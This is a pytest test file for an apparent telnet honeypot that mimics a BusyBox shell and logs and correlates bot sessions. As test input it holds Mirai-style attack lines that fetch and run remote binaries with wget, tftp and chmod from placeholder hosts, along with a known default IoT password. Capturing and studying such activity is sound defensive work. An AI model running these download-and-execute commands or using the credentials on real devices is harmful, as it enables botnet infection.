import asyncio

import pytest
from test_listener import drain, free_port

from flensburg.config import ShellConfig, load_config
from flensburg.pipeline import Pipeline
from flensburg.shell import ELF_HEADER, Session, Shells, strip_telnet, unescape_echo


def test_unescape_and_strip():
    assert unescape_echo(r"\147\141\171\x41\n") == b"gayA\n"
    assert unescape_echo(r"\0101") == b"A"
    assert strip_telnet(bytes([255, 251, 1]) + b"ro" + bytes([255, 255]) + b"ot") == \
        b"ro\xffot"
    assert strip_telnet(bytes([255, 250, 24, 0, 1, 255, 240]) + b"x") == b"x"


def test_session_answers_like_busybox():
    s = Session(ShellConfig())
    assert s.run_line("/bin/busybox ECCHI") == b"ECCHI: applet not found\r\n"
    assert s.run_line("enable") == b"-sh: enable: not found\r\n"
    assert s.run_line("system; shell; sh") == b""
    assert s.run_line("/bin/busybox echo -e '\\147\\141\\171'") == b"gay\r\n"
    assert s.run_line("cat /bin/echo") == ELF_HEADER
    assert b"ARMv7" in s.run_line("cat /proc/cpuinfo")
    assert s.run_line("cd /tmp || cd /var/run; /bin/busybox wget http://198.51.100.9/bins/x.arm7"
                      " -O dvr; chmod 777 dvr; ./dvr telnet.arm; /bin/busybox IHCCE") \
        .endswith(b"IHCCE: applet not found\r\n")
    assert s.downloads == ["http://198.51.100.9/bins/x.arm7"]
    s.run_line("tftp -g -r mips 203.0.113.4; echo -ne '\\x7f\\x45\\x4c\\x46' > .s")
    assert "203.0.113.4" in s.downloads and s.echo_bytes == 4
    assert s.run_line("foo") == b"-sh: foo: not found\r\n"
    assert len(s.commands) == 9


def run_shell(cfg, script):
    port = free_port()
    pipeline = Pipeline("t", 1000, [])
    shells = Shells([port], cfg, pipeline, host="127.0.0.1")

    async def main():
        await shells.start()
        try:
            reader, writer = await asyncio.open_connection("127.0.0.1", port)
            seen = b""
            for wait_for, send in script:
                while wait_for.encode() not in seen:
                    seen += await asyncio.wait_for(reader.read(4096), 2)
                seen = b""
                writer.write(send.encode())
                await writer.drain()
            await asyncio.sleep(0.2)
            writer.close()
            await asyncio.sleep(0.2)
        finally:
            await shells.stop()
    asyncio.run(main())
    return drain(pipeline)


def test_mirai_like_session():
    cfg = ShellConfig(capture_credentials=True, login="listed")
    recs = run_shell(cfg, [
        ("login: ", "root\r\n"), ("Password: ", "wrong\r\n"),
        ("login: ", "root\r\n"), ("Password: ", "xc3511\r\n"),
        ("# ", "enable\r\nsystem\r\n/bin/busybox MIRAI\r\n"),
        ("applet not found", "cd /tmp; wget http://198.51.100.9/m.sh; sh m.sh\r\n"),
        ("# ", "exit\r\n"),
    ])
    assert len(recs) == 1
    d = recs[0]["detail"]
    assert recs[0]["kind"] == "session" and d["logged_in"] and d["protocol"] == "telnet"
    assert d["logins"] == [["root", "wrong"], ["root", "xc3511"]]
    assert d["commands"] == ["enable", "system", "/bin/busybox MIRAI",
                             "cd /tmp; wget http://198.51.100.9/m.sh; sh m.sh"]
    assert d["downloads"] == ["http://198.51.100.9/m.sh"] and d["ended"] == "closed"
    assert "wget" in d["text"] and "xc3511" not in d["text"]


def test_third_try_and_redaction():
    recs = run_shell(ShellConfig(), [
        ("login: ", "a\r\n"), ("Password: ", "b\r\n"), ("login: ", "c\r\n"),
        ("Password: ", "d\r\n"), ("login: ", "e\r\n"), ("Password: ", "f\r\n"),
        ("# ", "uname -a\r\n"), ("# ", "exit\r\n"),
    ])
    d = recs[0]["detail"]
    assert d["logged_in"] and [u for u, _ in d["logins"]] == ["a", "c", "e"]
    assert {p for _, p in d["logins"]} == {"[redacted]"}


def test_config_accepts_shell_rules():
    cfg = load_config("examples/flensburg-vps.yaml")
    assert cfg.shell.login == "third"
    with pytest.raises(Exception, match="style"):
        from flensburg.config import PortRule
        PortRule(ports=[23], handler="shell", style="ssh")


def test_console_reads_sessions(tmp_path):
    import json

    from test_console_v2 import make_web, rec

    from flensburg.console.correlate import Correlator, command_sequence

    hub, _ = make_web(tmp_path)
    corr = Correlator(86400)
    for n, ip in enumerate(("192.0.2.1", "192.0.2.2")):
        r = rec(n + 1, ip=ip, port=23, kind="session")
        r["detail"] = {"handler": "shell", "protocol": "telnet", "logged_in": True,
                       "logins": [["root", "xc3511"]],
                       "commands": ["enable", f"/bin/busybox {'ECCHI' if n else 'IHCCE'}",
                                    f"cd /tmp; wget http://198.51.100.{n}/x.sh; sh x.sh"],
                       "downloads": [f"http://198.51.100.{n}/x.sh"],
                       "data_b64": "", "text": ""}
        hub.publish("vps", r)
        corr.observe(json.loads(hub.buffer[-1]))
    e = json.loads(hub.buffer[-1])
    assert e["cr"] == [["telnet", "root", "xc3511"]]
    assert "activity:shell" in e["tg"] and "tool:busybox-bot" in e["tg"]
    assert e["x"].startswith("shell · 3 cmds")
    rows = corr.list_patterns("commands", 0)
    assert rows[0]["sources"] == 2
    assert rows[0]["label"] == "enable ; /bin/busybox <check> ; cd /tmp ; wget <url> ; sh x.sh" \
        or rows[0]["label"].startswith("enable ; /bin/busybox <check>")
    assert command_sequence([]) is None
